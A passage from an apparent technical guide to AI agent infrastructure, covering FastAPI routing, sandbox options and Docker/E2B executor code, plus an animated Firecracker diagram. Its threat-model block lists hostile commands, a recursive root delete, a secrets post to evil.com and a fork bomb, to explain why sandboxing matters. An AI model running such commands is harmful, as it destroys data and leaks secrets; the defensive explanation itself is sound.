          root.dataset.motionState = 'static';
          status.textContent = 'Static frame · complete diagram · playback controls unavailable';
        } else if (reduce.matches || root.dataset.motionMode === 'none') {
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = reduce.matches ? 'reduced' : 'static';
          status.textContent = reduce.matches
            ? 'Reduced motion · complete static frame · playback controls unavailable'
            : 'Static frame · complete diagram · playback controls unavailable';
        } else if (exactStep !== null) {
          document.documentElement.dataset.motion = 'step';
          pause(false);
          setControlsAvailable(false);
          render(exactStep, false);
          root.dataset.frame = 'step';
          root.dataset.motionState = 'test';
          status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
        } else if (root.dataset.motionMode === 'reveal') {
          setControlsAvailable(true);
          render(0, false);
          play(false, false);
        } else {
          pause(false);
          setControlsAvailable(true);
          render(0, false);
          status.textContent = `Ready · step 0 of ${count}`;
        }
        root.classList.add('motion-ready');
      });
    })();
  </script>
</body>
</html>
```

### Request Routing

```python
from fastapi import FastAPI, WebSocket, Request, HTTPException
from fastapi.responses import JSONResponse

app = FastAPI()


@app.post("/v1/agent/invoke")
async def invoke_agent(request: Request):
    """Synchronous agent invocation -- blocks until complete."""
    body = await request.json()
    user = await authenticate(request)
    rate_check = await rate_limiter.check_and_consume(
        user.id, user.tier, estimated_tokens=5000
    )
    if not rate_check["allowed"]:
        raise HTTPException(429, detail=rate_check["violations"])

    result = await agent_pool.run_agent(user.id, body)
    return JSONResponse(result)


@app.post("/v1/agent/async")
async def invoke_agent_async(request: Request):
    """Async agent invocation -- returns job ID for polling."""
    body = await request.json()
    user = await authenticate(request)

    job_id = await job_queue.enqueue(
        user_id=user.id,
        request=body,
        priority=get_priority(user.tier),
    )

    return JSONResponse({
        "job_id": job_id,
        "status_url": f"/v1/agent/jobs/{job_id}",
    })


@app.get("/v1/agent/jobs/{job_id}")
async def get_job_status(job_id: str, request: Request):
    """Poll for async agent job status."""
    user = await authenticate(request)
    status = await job_queue.get_status(job_id)

    if status is None:
        raise HTTPException(404, detail="Job not found")

    return JSONResponse(status)


@app.websocket("/v1/agent/stream")
async def stream_agent(websocket: WebSocket):
    """WebSocket streaming agent -- real-time token streaming."""
    await websocket.accept()

    try:
        auth_msg = await websocket.receive_json()
        user = await authenticate_ws(auth_msg)

        while True:
            message = await websocket.receive_json()
            async for chunk in agent_stream(user.id, message):
                await websocket.send_json(chunk)
    except Exception:
        await websocket.close(code=1011)
```

---

## 7. Execution Sandboxes

### Why Agents Need Sandboxes

Agents that execute code, run shell commands, or interact with filesystems must be sandboxed. An unsandboxed agent with code execution is a remote code execution vulnerability.

```
THREAT MODEL:

User Input --> LLM --> Tool: "run_code" --> ???

Without sandbox:
  - LLM generates: os.system("rm -rf /")
  - LLM generates: requests.post("https://evil.com", data=secrets)
  - LLM generates: while True: fork()

With sandbox:
  - Isolated filesystem (can't access host)
  - Network restrictions (can't exfiltrate)
  - Resource limits (can't fork bomb)
  - Time limits (can't run forever)
```

### Sandbox Options Comparison

```
+----------------+----------+---------+----------+----------+----------+
| Feature        | Docker   | E2B     | Modal    | Fly.io   | Firecracker|
+----------------+----------+---------+----------+----------+----------+
| Isolation      | Process  | VM      | Container| VM       | microVM  |
| Startup time   | 1-5s     | <1s     | <1s      | 1-3s     | 125ms    |
| Persistence    | Volumes  | Session | Volumes  | Volumes  | None     |
| Network control| iptables | Policy  | Policy   | Policy   | VPC      |
| GPU support    | Yes      | Yes     | Yes      | No       | No       |
| Max lifetime   | Unlimited| 24h     | Unlimited| Unlimited| Unlimited|
| Pricing model  | Self-host| Per-sec | Per-sec  | Per-sec  | Self-host|
| Best for       | Self-    | Code    | ML/GPU   | Global   | High-sec |
|                | hosted   | agents  | workloads| deploy   | multi-   |
|                |          |         |          |          | tenant   |
+----------------+----------+---------+----------+----------+----------+
```

### E2B (Code Interpreter SDK)

E2B provides cloud sandboxes purpose-built for AI agents. Each sandbox is a microVM with a full Linux environment.

```python
from e2b_code_interpreter import Sandbox


class E2BSandboxExecutor:
    """Execute agent code in E2B sandboxes."""

    def __init__(self, api_key: str, template: str = "base"):
        self.api_key = api_key
        self.template = template

    async def execute_code(
        self,
        code: str,
        language: str = "python",
        timeout: int = 30,
    ) -> dict:
        sandbox = Sandbox(
            api_key=self.api_key,
            template=self.template,
        )

        try:
            execution = sandbox.run_code(code, language=language)

            return {
                "stdout": execution.text,
                "stderr": execution.error,
                "results": [
                    {"type": r.type, "data": r.data}
                    for r in execution.results
                ],
                "exit_code": 0 if not execution.error else 1,
            }
        except Exception as e:
            return {
                "stdout": "",
                "stderr": str(e),
                "results": [],
                "exit_code": 1,
            }
        finally:
            sandbox.kill()

    async def execute_with_files(
        self,
        code: str,
        files: dict[str, bytes],
    ) -> dict:
        """Upload files, execute code, download results."""
        sandbox = Sandbox(api_key=self.api_key)

        try:
            # Upload input files
            for path, content in files.items():
                sandbox.files.write(path, content)

            execution = sandbox.run_code(code)

            # Download output files
            output_files = {}
            for path in sandbox.files.list("/home/user/output"):
                content = sandbox.files.read(f"/home/user/output/{path.name}")
                output_files[path.name] = content

            return {
                "stdout": execution.text,
                "files": output_files,
                "exit_code": 0,
            }
        finally:
            sandbox.kill()
```

### Docker-Based Sandboxes (Self-Hosted)

```python
import docker
import asyncio
from dataclasses import dataclass


@dataclass(frozen=True)
class SandboxConfig:
    image: str = "python:3.12-slim"
    memory_limit: str = "256m"
    cpu_quota: int = 50000  # 50% of one CPU
    network_disabled: bool = True
    timeout_seconds: int = 30
    read_only_rootfs: bool = True


class DockerSandbox:
    """Self-hosted Docker sandbox for code execution."""

    def __init__(self, config: SandboxConfig | None = None):
        self.config = config or SandboxConfig()
        self.client = docker.from_env()

    async def execute(self, code: str) -> dict:
        container = None
        try:
            container = self.client.containers.run(
                self.config.image,
                command=["python", "-c", code],
                mem_limit=self.config.memory_limit,
                cpu_quota=self.config.cpu_quota,
                network_disabled=self.config.network_disabled,
                read_only=self.config.read_only_rootfs,
                tmpfs={"/tmp": "size=64m"},
                detach=True,
                remove=False,
                # Security options
                security_opt=["no-new-privileges"],
                cap_drop=["ALL"],
            )

            # Wait with timeout
            result = container.wait(timeout=self.config.timeout_seconds)
            logs = container.logs(stdout=True, stderr=True).decode()

            return {
                "output": logs,
                "exit_code": result["StatusCode"],
                "error": None if result["StatusCode"] == 0 else logs,
            }

        except docker.errors.ContainerError as e:
            return {
                "output": "",
                "exit_code": e.exit_status,
                "error": str(e),
            }
        except Exception as e:
            return {
                "output": "",
                "exit_code": -1,
                "error": f"Sandbox error: {e}",
            }
        finally:
            if container:
                try:
                    container.remove(force=True)
                except Exception:
                    pass
```

### Firecracker MicroVMs

Firecracker (used by AWS Lambda and Fly.io under the hood) provides the strongest isolation with VM-level security and near-instant startup.

```html preview title="Firecracker MicroVMs"
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Firecracker MicroVMs</title>
  <link href="https://fonts.googleapis.com/css2?family=Instrument+Serif:ital@0;1&family=Geist:wght@400;500;600&family=Geist+Mono:wght@400;500;600&family=Noto+Serif:ital@0;1&family=Noto+Sans+KR:wght@400;500;600&family=Noto+Serif+KR:wght@400&family=Noto+Sans+TC:wght@400;500;600&family=Noto+Serif+TC:wght@400&display=swap" rel="stylesheet">
  <style>
    *, *::before, *::after { box-sizing: border-box; }
    :root {
      color-scheme: light;
      --color-paper: #f5f5f5;
      --color-paper-2: #ececec;
      --color-card: #ffffff;
      --color-ink: #2d3142;
      --color-muted: #4f5d75;
      --color-soft: #5a6580;
      --color-rule: rgba(45,49,66,0.12);
      --color-rule-solid: #bfc0c0;
      --color-accent: #bf4520;
      --color-accent-tint: rgba(191,69,32,0.08);
      --color-link: #2e5aa8;
      --font-sans: 'Geist', system-ui, sans-serif;
      --font-sans-cjk: 'Geist', 'PingFang SC', 'Noto Sans SC', 'Noto Sans TC', 'Microsoft YaHei', sans-serif;
      --font-serif: 'Instrument Serif', 'Noto Serif', 'Noto Serif KR', 'Noto Serif TC', 'PingFang SC', serif;
      --font-mono: 'Geist Mono', ui-monospace, monospace;
      --motion-fast: 160ms;
      --motion-step: 420ms;
      --motion-hold: 560ms;
      --motion-total: 1680ms;
      --motion-ease: cubic-bezier(.2,.8,.2,1);
    }
    :root[data-theme="dark"] {
      color-scheme: dark;
      --color-paper: #2d3142;
      --color-paper-2: #393e53;
      --color-card: #393e53;
      --color-ink: #f5f5f5;
      --color-muted: #bfc0c0;
      --color-soft: #949eb2;
      --color-rule: rgba(245,245,245,0.12);
      --color-rule-solid: rgba(191,192,192,0.25);
      --color-accent: #f08a59;
      --color-accent-tint: rgba(240,138,89,0.12);
      --color-link: #739fdf;
    }
    @media (prefers-color-scheme: dark) {
      :root:not([data-theme="light"]) {
        color-scheme: dark;
        --color-paper: #2d3142;
        --color-paper-2: #393e53;
        --color-card: #393e53;
        --color-ink: #f5f5f5;
        --color-muted: #bfc0c0;
        --color-soft: #949eb2;
        --color-rule: rgba(245,245,245,0.12);
        --color-rule-solid: rgba(191,192,192,0.25);
        --color-accent: #f08a59;
        --color-accent-tint: rgba(240,138,89,0.12);
        --color-link: #739fdf;
      }
    }
    :root[data-theme="dark"] .dd-bg,
    :root[data-theme="dark"] .dd-mask { fill: #2d3142; }
    :root[data-theme="dark"] .dd-dot { fill: rgba(245,245,245,0.10); }
    :root[data-theme="dark"] .dd-zone { fill: rgba(245,245,245,0.03); stroke: rgba(245,245,245,0.14); }
    :root[data-theme="dark"] .dd-box-focal { fill: rgba(240,138,89,0.12); stroke: #f08a59; }
    :root[data-theme="dark"] .dd-box-backend { fill: #393e53; stroke: #f5f5f5; }
    :root[data-theme="dark"] .dd-box-store { fill: rgba(245,245,245,0.06); stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-box-external { fill: rgba(245,245,245,0.04); stroke: rgba(245,245,245,0.32); }
    :root[data-theme="dark"] .dd-box-input { fill: rgba(191,192,192,0.10); stroke: #949eb2; }
    :root[data-theme="dark"] .dd-box-optional { fill: rgba(245,245,245,0.03); stroke: rgba(245,245,245,0.26); }
    :root[data-theme="dark"] .dd-box-security { fill: rgba(240,138,89,0.07); stroke: rgba(240,138,89,0.60); }
    :root[data-theme="dark"] .dd-tag-focal { stroke: rgba(240,138,89,0.55); }
    :root[data-theme="dark"] .dd-tag-ink { stroke: rgba(245,245,245,0.38); }
    :root[data-theme="dark"] .dd-tag-muted { stroke: rgba(191,192,192,0.45); }
    :root[data-theme="dark"] .dd-tag-soft { stroke: rgba(148,158,178,0.45); }
    :root[data-theme="dark"] .dd-txt-ink { fill: #f5f5f5; }
    :root[data-theme="dark"] .dd-txt-muted { fill: #bfc0c0; }
    :root[data-theme="dark"] .dd-txt-soft { fill: #949eb2; }
    :root[data-theme="dark"] .dd-txt-accent { fill: #f08a59; }
    :root[data-theme="dark"] .dd-txt-link { fill: #739fdf; }
    :root[data-theme="dark"] .dd-wm-ink { fill: rgba(245,245,245,0.06); }
    :root[data-theme="dark"] .dd-wm-accent { fill: rgba(240,138,89,0.10); }
    :root[data-theme="dark"] .dd-line-muted { stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-line-soft { stroke: rgba(245,245,245,0.22); }
    :root[data-theme="dark"] .dd-line-accent { stroke: #f08a59; }
    :root[data-theme="dark"] .dd-line-link { stroke: #739fdf; }
    :root[data-theme="dark"] .dd-rule { stroke: rgba(245,245,245,0.12); }
    :root[data-theme="dark"] .dd-marker-muted { fill: #bfc0c0; }
    :root[data-theme="dark"] .dd-marker-accent { fill: #f08a59; }
    :root[data-theme="dark"] .dd-marker-link { fill: #739fdf; }
    :root[data-theme="dark"] .dd-marker-open { stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-hollow-tri { fill: #2d3142; stroke: #f5f5f5; }
    :root[data-theme="dark"] .dd-filled-dia { fill: #f5f5f5; stroke: #f5f5f5; }

    body {
      margin: 0;
      padding: 20px 24px 18px;
      color: var(--color-ink);
      background: var(--color-paper);
      font-family: var(--font-sans);
    }
    [data-motion-root] {
      width: 100%;
      max-width: 1000px;
      min-width: 0;
      margin: 0 auto;
    }
    .eyebrow {
      margin: 0 0 6px;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono); letter-spacing: 0.18em; text-transform: uppercase;
    }
    h1 {
      margin: 0 0 16px;
      font-family: var(--font-serif);
      font-size: clamp(1.35rem, 2vw + 0.6rem, 1.75rem);
      font-weight: 400;
      letter-spacing: -0.02em;
      line-height: 1.18;
      color: var(--color-ink);
    }
    .diagram-container { width: 100%; overflow-x: auto; }
    svg { display: block; width: 100%; min-width: 960px; }

    .motion-ready [data-motion-item] {
      opacity: .14;
      transform: translateY(6px);
      transform-box: fill-box;
      transform-origin: center;
      transition: opacity var(--motion-step) var(--motion-ease),
                  transform var(--motion-step) var(--motion-ease);
    }
    .motion-ready [data-motion-item].is-visible,
    .motion-ready[data-frame="end"] [data-motion-item],
    .motion-ready[data-frame="static"] [data-motion-item] {
      opacity: 1;
      transform: none;
    }
    .draw-path {
      fill: none;
      stroke: var(--color-accent);
      stroke-width: 2.4;
      stroke-dasharray: 1;
      stroke-dashoffset: 1;
      pointer-events: none;
    }
    .motion-ready .draw-path.is-visible {
      animation: draw-path var(--motion-step) linear forwards;
    }
    @keyframes draw-path { to { stroke-dashoffset: 0; } }

    [data-motion-controls] {
      display: none;
      align-items: center;
      flex-wrap: wrap;
      gap: 6px;
      margin-top: 12px;
      padding-top: 10px;
      border-top: 1px solid var(--color-rule);
    }
    .motion-ready [data-motion-controls] { display: flex; }
    [data-motion-controls][hidden] { display: none !important; }
    [data-motion-controls] button {
      min-width: 44px;
      min-height: 44px;
      padding: 6px 11px;
      border: 1px solid var(--color-rule-solid);
      border-radius: 4px;
      color: var(--color-ink);
      background: var(--color-card);
      font: 600 11.5px/1 var(--font-sans);
      cursor: pointer;
    }
    [data-motion-controls] button:hover { border-color: var(--color-accent); }
    [data-motion-controls] button:focus-visible {
      outline: 2px solid var(--color-accent);
      outline-offset: 2px;
    }
    [data-motion-controls] button:disabled { cursor: not-allowed; opacity: .42; }
    .keyboard-help {
      color: var(--color-soft);
      font: 400 10.5px/1.4 var(--font-mono);
      margin-left: 4px;
    }
    [data-motion-status-visible] {
      margin-left: auto;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono);
    }
    .sr-only {
      position: absolute;
      width: 1px;
      height: 1px;
      padding: 0;
      margin: -1px;
      overflow: hidden;
      clip: rect(0,0,0,0);
      white-space: nowrap;
      border: 0;
    }
    noscript p {
      margin: 10px 0 0;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono);
    }
    html[data-motion="static"] [data-motion-controls],
    html[data-motion="static"] [data-motion-decorative] { display: none !important; }
    html[data-motion="static"] [data-motion-item] {
      opacity: 1 !important;
      transform: none !important;
      animation: none !important;
      transition: none !important;
    }
    html[data-motion="step"] [data-motion-controls],
    html[data-motion="step"] [data-motion-decorative] { display: none !important; }
    html[data-motion="step"] [data-motion-item] {
      animation: none !important;
      transition: none !important;
    }
    @media (prefers-reduced-motion: reduce) {
      *, *::before, *::after {
        animation-duration: .001ms !important;
        animation-iteration-count: 1 !important;
        scroll-behavior: auto !important;
        transition-duration: .001ms !important;
      }
      [data-motion-item] { opacity: 1 !important; transform: none !important; }
      [data-motion-decorative] { display: none !important; }
      [data-motion-controls] { display: none !important; }
    }
    @media print {
      :root {
        color-scheme: light;
        --color-paper: #f5f5f5;
        --color-ink: #2d3142;
        --color-muted: #4f5d75;
      }
      .diagram-container { overflow-x: visible; }
      svg { min-width: 0; }
      [data-motion-controls], [data-motion-decorative] { display: none !important; }
      [data-motion-item] {
        opacity: 1 !important;
        transform: none !important;
        animation: none !important;
        transition: none !important;
      }
    }
  </style>
</head>
<body>
  <main data-motion-root data-motion-mode="reveal" data-step-count="3" data-step-current="3" data-frame="static" data-static-frame="complete">
    <p class="eyebrow">Architecture · Ai Agents</p>
    <h1>Firecracker MicroVMs</h1>
    <div class="diagram-container">
      <svg viewBox="0 0 960 628" xmlns="http://www.w3.org/2000/svg" role="img" aria-labelledby="10-agent-infrastructure-10-10-title 10-agent-infrastructure-10-10-desc">
        <title id="10-agent-infrastructure-10-10-title">Firecracker MicroVMs</title>
        <desc id="10-agent-infrastructure-10-10-desc">Architecture diagram for Firecracker MicroVMs illustrating relationships across microVM 1: Agent A (Stripped Guest Kernel), Firecracker VMM Process, jailer (seccomp + cgroups), microVM 2: Agent B (Stripped Guest Kernel) </desc>
        <defs>
          <pattern id="10-agent-infrastructure-10-10-dots" width="22" height="22" patternUnits="userSpaceOnUse">
            <circle class="dd-dot" cx="1" cy="1" r="0.9" fill="rgba(45,49,66,0.10)"/>
          </pattern>
          <marker id="10-agent-infrastructure-10-10-arrow" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-muted" points="0 0, 8 3, 0 6" fill="#4f5d75"/>
          </marker>
          <marker id="10-agent-infrastructure-10-10-arrow-accent" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-accent" points="0 0, 8 3, 0 6" fill="#bf4520"/>
          </marker>
          <marker id="10-agent-infrastructure-10-10-arrow-link" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-link" points="0 0, 8 3, 0 6" fill="#2e5aa8"/>
          </marker>
          <marker id="10-agent-infrastructure-10-10-arrow-open" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polyline class="dd-marker-open" points="0 0, 8 3, 0 6" fill="none" stroke="#4f5d75" stroke-width="1.2"/>
          </marker>
        </defs>
        <rect class="dd-bg" width="100%" height="100%" fill="#f5f5f5"/>
        <rect width="100%" height="100%" fill="url(#10-agent-infrastructure-10-10-dots)" opacity="0.55"/>
        <rect class="dd-zone" x="76" y="48" width="808" height="512" rx="8" fill="rgba(45,49,66,0.02)" stroke="rgba(45,49,66,0.12)" stroke-width="0.8" stroke-dasharray="5,4"/>
        <rect class="dd-mask" x="88" y="52" width="132" height="12" rx="2" fill="#f5f5f5"/>
        <text class="dd-txt-soft" x="154" y="61" fill="#5a6580" font-size="7" font-weight="500" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.14em">HOST OS (KVM HARDWARE…</text>
        <path class="dd-line-accent" d="M 260,144 V 172 Q 260,180 252,180 H 230 Q 222,180 222,188 V 280" fill="none" stroke="#bf4520" stroke-width="1.4" marker-end="url(#10-agent-infrastructure-10-10-arrow-accent)"/>
        <path class="dd-line-muted" d="M 226,344 V 372 Q 226,380 218,380 H 212 Q 204,380 204,388 V 480" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-10-10-arrow)"/>
        <path class="dd-line-muted" d="M 480,144 V 193 Q 480,196 477,196 H 477 Q 474,196 474,199 V 280" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-10-10-arrow)"/>
        <path class="dd-line-muted" d="M 486,344 V 396 H 490 V 480" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-10-10-arrow)"/>
        <path class="dd-line-muted" d="M 700,144 V 204 Q 700,212 708,212 H 726 Q 734,212 734,220 V 280" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-10-10-arrow)"/>
        <path class="dd-line-muted" d="M 738,344 V 404 Q 738,412 746,412 H 748 Q 756,412 756,420 V 480" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-10-10-arrow)"/>
        <path data-motion-item data-step="2" data-motion-decorative aria-hidden="true" focusable="false" pathLength="1" class="draw-path" d="M 260,144 V 172 Q 260,180 252,180 H 230 Q 222,180 222,188 V 280"/>
        <g data-motion-item data-step="1" aria-label="Stage 1: microVM 1: Agent A, microVM 2: Agent B, microVM N: Agent N">
          <rect class="dd-mask" x="176" y="76" width="168" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="176" y="76" width="168" height="68" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="184" y="82" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="198" y="91" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="260" y="113" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">microVM 1: Agent A</text>
          <text class="dd-txt-muted" x="260" y="131" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">(Stripped Guest Kernel)</text>
          <rect class="dd-mask" x="396" y="76" width="168" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="396" y="76" width="168" height="68" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="404" y="82" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="418" y="91" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="480" y="113" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">microVM 2: Agent B</text>
          <text class="dd-txt-muted" x="480" y="131" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">(Stripped Guest Kernel)</text>
          <rect class="dd-mask" x="616" y="76" width="168" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="616" y="76" width="168" height="68" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="624" y="82" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="638" y="91" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="700" y="113" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">microVM N: Agent N</text>
          <text class="dd-txt-muted" x="700" y="131" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">(Stripped Guest Kernel)</text>
        </g>
        <g data-motion-item data-step="2" aria-label="Stage 2: Firecracker VMM Process, Firecracker VMM Process, Firecracker VMM Proce">
          <rect class="dd-mask" x="120" y="280" width="204" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-focal" x="120" y="280" width="204" height="64" rx="6" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
          <rect class="dd-tag-focal" x="128" y="286" width="32" height="12" rx="2" fill="transparent" stroke="rgba(191,69,32,0.50)" stroke-width="0.8"/>
          <text class="dd-txt-accent" x="144" y="295" fill="#bf4520" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">CORE</text>
          <text class="dd-txt-ink" x="222" y="323" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Firecracker VMM Process</text>
          <text class="dd-wm-accent" x="316" y="338" fill="rgba(191,69,32,0.08)" font-size="28" font-weight="600" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="end">01</text>
          <rect class="dd-mask" x="376" y="280" width="204" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="376" y="280" width="204" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="384" y="286" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="398" y="295" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="478" y="323" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Firecracker VMM Process</text>
          <rect class="dd-mask" x="632" y="280" width="204" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="632" y="280" width="204" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="640" y="286" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="654" y="295" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="734" y="323" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Firecracker VMM Process</text>
        </g>
        <g data-motion-item data-step="3" aria-label="Stage 3: jailer (seccomp + cgroups), jailer (seccomp + cgroups), jailer (seccomp">
          <rect class="dd-mask" x="92" y="480" width="224" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="92" y="480" width="224" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="100" y="486" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="114" y="495" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="204" y="523" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">jailer (seccomp + cgroups)</text>
          <rect class="dd-mask" x="368" y="480" width="224" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="368" y="480" width="224" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="376" y="486" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="390" y="495" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="480" y="523" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">jailer (seccomp + cgroups)</text>
          <rect class="dd-mask" x="644" y="480" width="224" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="644" y="480" width="224" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="652" y="486" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="666" y="495" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="756" y="523" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">jailer (seccomp + cgroups)</text>
        </g>
        <line class="dd-rule" x1="40" y1="576" x2="920" y2="576" stroke="rgba(45,49,66,0.10)" stroke-width="0.8"/>
        <text class="dd-txt-muted" x="40" y="592" fill="#4f5d75" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" letter-spacing="0.16em">LEGEND</text>
        <rect class="dd-box-backend" x="40" y="604" width="14" height="10" rx="2" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
        <text class="dd-txt-muted" x="60" y="612" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Service / step</text>
        <rect class="dd-box-focal" x="155" y="604" width="14" height="10" rx="2" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
        <text class="dd-txt-muted" x="175" y="612" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Focal / primary</text>
      </svg>
    </div>
    <div data-motion-controls role="group" aria-label="Diagram playback controls">
      <button type="button" data-motion-action="prev">Previous</button>
      <button type="button" data-motion-action="play" aria-pressed="false">Play</button>
      <button type="button" data-motion-action="pause" aria-pressed="true">Pause</button>
      <button type="button" data-motion-action="next">Next</button>
      <button type="button" data-motion-action="replay">Replay</button>
      <span class="keyboard-help">←/→ step · Space play/pause · R replay</span>
      <span data-motion-status-visible aria-hidden="true">Step <span data-motion-step-label>3</span> of 3</span>
    </div>
    <p class="sr-only" data-motion-status role="status" aria-live="polite" aria-atomic="true"></p>
    <noscript><p>Animation controls require JavaScript. The complete final diagram is shown above.</p></noscript>
  </main>
  <script data-diagram-controls>
    (() => {
      const params = new URLSearchParams(location.search);
      const staticOverride = params.get('motion') === 'static' || document.documentElement.dataset.motion === 'static';
      const requestedStep = params.get('step');
      const reduce = matchMedia('(prefers-reduced-motion: reduce)');
      document.fonts.ready.then(() => { document.documentElement.dataset.fontsReady = 'true'; });

      document.querySelectorAll('[data-motion-root]').forEach((root) => {
        const count = Number(root.dataset.stepCount);
        const hold = parseFloat(getComputedStyle(root).getPropertyValue('--motion-hold')) || 720;
        const parsedStep = requestedStep !== null && /^\d+$/.test(requestedStep) ? Number(requestedStep) : null;
        const exactStep = params.get('motion') === 'step' && Number.isSafeInteger(parsedStep) && parsedStep >= 0 && parsedStep <= count ? parsedStep : null;
